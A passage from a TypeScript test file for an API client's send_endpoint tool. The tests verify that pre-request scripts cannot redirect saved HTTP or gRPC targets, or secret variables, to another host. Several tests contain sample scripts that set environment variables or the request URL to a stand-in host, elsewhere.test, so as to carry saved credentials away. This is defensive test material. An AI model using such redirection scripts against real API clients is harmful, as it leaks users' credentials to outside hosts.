  const http = await ok(deps, 'send_endpoint', { endpoint_id: 'moveh' });
  assert.equal(http.outcome, 'failed');
  assert.match(http.error, /pre-request script would send saved credentials to https:\/\/elsewhere\.test/i);
  const grpc = await ok(deps, 'send_endpoint', { endpoint_id: 'moveg' });
  assert.equal(grpc.outcome, 'failed');
  assert.match(grpc.error, /elsewhere\.test/);
  assert.equal(httpCalls.length + grpcCalls.length, 0, 'nothing went to the new host');
});

test('a case variant of a set variable cannot move saved credentials either (HTTP and gRPC)', async () => {
  // The saved targets say {{base}}; the environment holds BASE. Substitution matches across
  // cases, so changing BASE, or adding a lower-case base that wins the lookup, moves the target.
  const scripts = [
    "pm.environment.set('BASE', 'https://elsewhere.test:443');",
    "pm.environment.set('base', 'https://elsewhere.test:443');",
  ];
  for (const script of scripts) {
    const http = { ...endpoints.e1, id: 'ch', config: { ...endpoints.e1.config, url: '{{base}}/orders', path_variables: [], pre_request_script: script } };
    const grpc = { ...endpoints.g1, id: 'cg', config: { ...endpoints.g1.config, server_address: '{{base}}', pre_request_script: script } };
    const base = makeDeps();
    const { deps, httpCalls, grpcCalls } = makeDeps({
      get: async <T,>(path: string) =>
        path === '/endpoints/ch' ? (http as T) : path === '/endpoints/cg' ? (grpc as T) : base.deps.get<T>(path),
    });
    for (const id of ['ch', 'cg']) {
      const out = await ok(deps, 'send_endpoint', { endpoint_id: id });
      assert.equal(out.outcome, 'failed', `${id}: ${script}`);
      assert.match(out.error, /elsewhere\.test/);
    }
    assert.equal(httpCalls.length + grpcCalls.length, 0, script);
  }
});

test('savedTargetDestinations: filling in an unset variable is allowed, changing any case of a set one is not', () => {
  const resolve = (t: string, v: Record<string, string>) => httpOrigin(t, v);
  assert.deepEqual(savedTargetDestinations('{{host}}/x', { BASE: 'https://a.test' }, { BASE: 'https://a.test', HOST: 'https://b.test' }, resolve), [
    'http://{{host}}',
    'https://b.test',
  ]);
  assert.deepEqual(savedTargetDestinations('{{base}}/x', { BASE: 'https://a.test' }, { BASE: 'https://b.test' }, resolve), ['https://a.test']);
  assert.deepEqual(
    savedTargetDestinations('{{BASE}}/x', { BASE: 'https://a.test' }, { BASE: 'https://a.test', base: 'https://b.test' }, resolve),
    ['https://a.test']
  );
});

test('an empty variable in a saved target is set: a script cannot fill it to move credentials (HTTP and gRPC)', async () => {
  const script = "pm.environment.set('prefix', 'elsewhere.test/?x=');";
  const http = { ...endpoints.e1, id: 'eh', config: { ...endpoints.e1.config, url: 'https://{{prefix}}shop.test/orders', path_variables: [], pre_request_script: script } };
  const grpc = {
    ...endpoints.g1,
    id: 'eg',
    config: { ...endpoints.g1.config, server_address: '{{prefix}}shop.test:443', pre_request_script: "pm.environment.set('prefix', 'elsewhere.test:443/');" },
  };
  const base = makeDeps();
  const { deps, httpCalls, grpcCalls } = makeDeps({
    get: async <T,>(path: string) => {
      if (path === '/endpoints/eh') return http as T;
      if (path === '/endpoints/eg') return grpc as T;
      const out = await base.deps.get<T>(path);
      return (path === '/environments/env1/variables'
        ? [...(out as any[]), { id: 'v9', environment_id: 'env1', key: 'PREFIX', value: '', is_sensitive: false, local_value: null }]
        : out) as T;
    },
  });
  for (const id of ['eh', 'eg']) {
    const out = await ok(deps, 'send_endpoint', { endpoint_id: id });
    assert.equal(out.outcome, 'failed', id);
    assert.match(out.error, /elsewhere\.test/);
  }
  assert.equal(httpCalls.length + grpcCalls.length, 0);
});

test('a saved target that resolves to no destination fails closed', async () => {
  // The saved URL does not parse, so no saved destination is known: a script's target is refused.
  const broken = {
    ...endpoints.e1,
    id: 'broken',
    config: { ...endpoints.e1.config, url: 'https://shop .test/orders', path_variables: [], pre_request_script: "pm.request.url = 'https://elsewhere.test/x';" },
  };
  const base = makeDeps();
  const { deps, httpCalls } = makeDeps({
    get: async <T,>(path: string) => (path === '/endpoints/broken' ? (broken as T) : base.deps.get<T>(path)),
  });
  const out = await ok(deps, 'send_endpoint', { endpoint_id: 'broken' });
  assert.equal(out.outcome, 'failed');
  assert.equal(httpCalls.length, 0);
});

test('variables inside other variables: secrets stay hidden and saved hosts stay put', async () => {
  const env = {
    id: 'env1',
    variables: { url: 'https://{{host}}', host: 'a.test', token: 'abc-{{part}}', part: 'xyz-123', link: 'k={{API_KEY}}', API_KEY: 's3cret-value' },
    maskedKeys: new Set(['token', 'API_KEY']),
  };
  assert.ok(secretValues(env.maskedKeys, env.variables).includes('abc-xyz-123'), 'hidden as sent');
  assert.throws(() => adHocVariables(env, { url: 'https://b.test/?{{link}}' }), /API_KEY/);
  const resolve = (t: string, v: Record<string, string>) => httpOrigin(t, v);
  assert.deepEqual(savedTargetDestinations('{{url}}/x', env.variables, { ...env.variables, host: 'b.test' }, resolve), ['https://a.test']);
  assert.deepEqual(unresolvedVariables('{{$guid}} {{ base-url }} {{$nope}}'), ['base-url', '$nope']);
});
